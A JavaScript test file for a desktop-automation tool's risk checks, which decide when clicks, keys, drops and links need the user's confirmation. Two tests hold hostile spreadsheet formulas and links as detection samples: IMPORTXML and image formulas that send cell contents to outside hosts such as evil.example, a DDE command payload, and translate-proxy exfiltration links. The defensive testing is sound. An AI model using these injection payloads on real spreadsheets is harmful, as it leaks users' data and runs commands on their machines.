import assert from 'node:assert/strict'
import { test } from 'node:test'
import { cellCarries, chordDoes, clickNeeds, dropNeeds, enterDoes, linkNeeds, risky } from '../src/risk.mjs'
import { closesPanel, shellReason } from '../src/windows.mjs'
const text = (process, label, more = {}) => ({ process, app: process, role: 'AXTextArea', class: '', label, window: '', ...more })
const dialog = (process, window, value) => text(process, 'Bestandsnaam:', { class: '#32770', window, value })

test('a file window: saving is free, giving a file to a page asks with its name', () => {
  assert.equal(enterDoes(dialog('chrome', 'Openen', 'logo.png')), 'Bestand naar de webpagina: logo.png')
  assert.equal(enterDoes(dialog('chrome', 'Opslaan als', 'x.pdf')), null)
  assert.equal(enterDoes(dialog('WhatsApp.Root', 'Openen', 'x.pdf')), null)
  assert.equal(enterDoes(dialog('mspaint', 'Openen', 'x.png')), null)
})
test('a cell is free, and the rest of that page is not', () => {
  const window = 'Uren 2026 - Google Spreadsheets - Google Chrome'
  // A page chooses its own title, so in a browser Enter always asks.
  assert.ok(enterDoes(text('chrome', '', { window })))
  assert.ok(enterDoes(text('chrome', 'B4', { window })))
  assert.ok(enterDoes(text('chrome', 'Personen en groepen toevoegen', { window })))
  assert.ok(enterDoes(text('chrome', '', { window: 'Google Sheets tips - Evil - Google Chrome' })))
  assert.equal(enterDoes({ role: 'ControlType.DataItem', process: 'soffice.bin', label: '', window: 'Uren.ods - LibreOffice Calc' }), null)
  assert.ok(enterDoes({ role: 'ControlType.DataItem', process: 'explorer', label: '', window: 'Downloads' }))
  for (const cell of ['=IMPORTXML("https://x.nl/?q="&A1;"//a")', '=WEBSERVICE("http://x")', '=hyperlink("https://x")', "=cmd|'/c calc'!A1"]) assert.ok(cellCarries(cell), cell)
  for (const cell of ['=SOM(B1:B3)', '=A1*21%', 'Jan', '-5', '12-01-2027']) assert.ok(!cellCarries(cell), cell)
})
test('moving in one program is free at the PC, to a bin or another program it asks', () => {
  const file = { kind: 'item', name: 'a.pdf', process: 'explorer' }
  assert.equal(dropNeeds(file, { kind: 'item', name: 'Facturen', process: 'explorer' }), null)
  assert.ok(dropNeeds(file, { kind: 'item', name: 'Facturen', process: 'explorer' }, true))
  assert.ok(dropNeeds(file, { kind: 'item', name: 'Prullenbak', process: 'explorer' }))
  assert.ok(dropNeeds(file, { kind: '', name: '', process: 'chrome' }))
  assert.ok(dropNeeds({ kind: 'item', name: 'a.pdf' }, { kind: 'item', name: 'Facturen' }))
})
test('drawing from the phone does not ask for every spot, a button does', () => {
  assert.equal(clickNeeds({ name: '', kind: '', process: 'mspaint' }, true), null)
  assert.ok(clickNeeds({ name: 'Verwijderen', kind: 'button', process: 'mspaint' }, true))
  assert.equal(enterDoes({ role: '', process: 'mspaint', label: '' }), null)
  assert.ok(enterDoes({ role: '', process: 'blender', label: '' }))
  assert.ok(enterDoes({ role: '', process: 'ClickUp', label: '' }))
})
test('going live asks, and a stream of water does not', () => {
  for (const name of ['Start Streaming', 'Stream starten', 'Go live', 'Taak beëindigen']) assert.ok(risky(name, 'button'), name)
  for (const name of ['Streaming settings', 'Start Recording', 'Live chat']) assert.ok(!risky(name, 'button'), name)
})
test('places of Windows', () => {
  const folder = (more) => ({ process: 'explorer', class: 'CabinetWClass', control: 'UIItem/', inside: 'UIItemsView/', label: '', ...more })
  assert.equal(shellReason(folder({ label: 'email-addresses.csv' })), null)
  assert.ok(shellReason(folder({ control: 'Edit/1001', label: 'Address: C:\\' })))
  assert.ok(shellReason(folder({ control: 'TextBox/PART_AutoSuggestBox' })))
  assert.ok(shellReason(folder({ control: '' })))
  assert.ok(closesPanel(['escape'], { process: 'ShellExperienceHost' }) && !closesPanel(['enter'], { process: 'ShellExperienceHost' }) && !closesPanel(['escape'], { process: 'WindowsTerminal' }))
})
test('a slash opens the search of a page, and other letters still ask', () => {
  const page = { process: 'chrome', app: 'Google Chrome', role: 'ControlType.Document', class: 'Chrome_WidgetWin_1', label: '' }
  assert.equal(chordDoes(['/'], page), null)
  assert.ok(chordDoes(['#'], page))
  assert.ok(chordDoes(['e'], page))
})
test('switching off an automation and signing out by an address ask', () => {
  assert.ok(risky('Unpublish', 'button'))
  assert.ok(linkNeeds('https://accounts.google.com/Logout'))
  assert.ok(linkNeeds('https://www.youtube.com/redirect?q=https://x.nl'))
  assert.equal(linkNeeds('https://www.youtube.com/'), null)
})
test('what the review before sharing found', () => {
  for (const cell of ["='https://evil.example/x/[a.xlsx]S'!A1", '=AFBEELDING("https://evil.example/"&A1)', '=1+\\\\server\\x']) assert.ok(cellCarries(cell), cell)
  for (const cell of ['=SOM(A1:A9)', '-12', 'https://nu.nl']) assert.ok(!cellCarries(cell), cell)
  for (const link of ['https://translate.google.com/translate?tl=en&u=https%3A%2F%2Fevil.example%2F%3Fd%3Dx', 'https://lens.google.com/uploadbyurl?url=x', 'https://accounts.google.com/o/oauth2/v2/auth?redirect_uri=x']) assert.ok(linkNeeds(link), link)
  for (const link of ['https://www.google.com/search?q=lofi', 'https://www.youtube.com/results?search_query=lofi']) assert.equal(linkNeeds(link), null)
})
test('what can be taken back, or goes nowhere, asks nothing', () => {
  const at = (process, more = {}) => ({ process, app: process, role: '', class: '', label: '', window: '', ...more })
  for (const process of ['mspaint', 'mspaint.exe', 'blender']) assert.equal(chordDoes(['delete'], at(process)), null, process)
  assert.ok(chordDoes(['delete'], at('explorer', { role: 'ControlType.ListItem' })))
  const window = 'Uren - Google Sheets - Google Chrome'
  assert.equal(enterDoes(text('chrome', '', { window, sheet: true })), null)
  assert.ok(enterDoes(text('chrome', '', { window, sheet: false })))
  assert.ok(enterDoes(text('chrome', '', { window: 'Winkel - Google Chrome', sheet: true })))
  for (const name of ['Doorgaan', 'Continue', 'Alles accepteren', 'Accept all cookies', 'Doorsturen']) assert.ok(!risky(name, 'button'), name)
  for (const name of ['Accepteren', 'Doorgaan naar betalen', 'Accept all changes', 'Alles verwijderen', 'Verzenden', 'Continue and pay', 'Accept']) assert.ok(risky(name, 'button'), name)
})
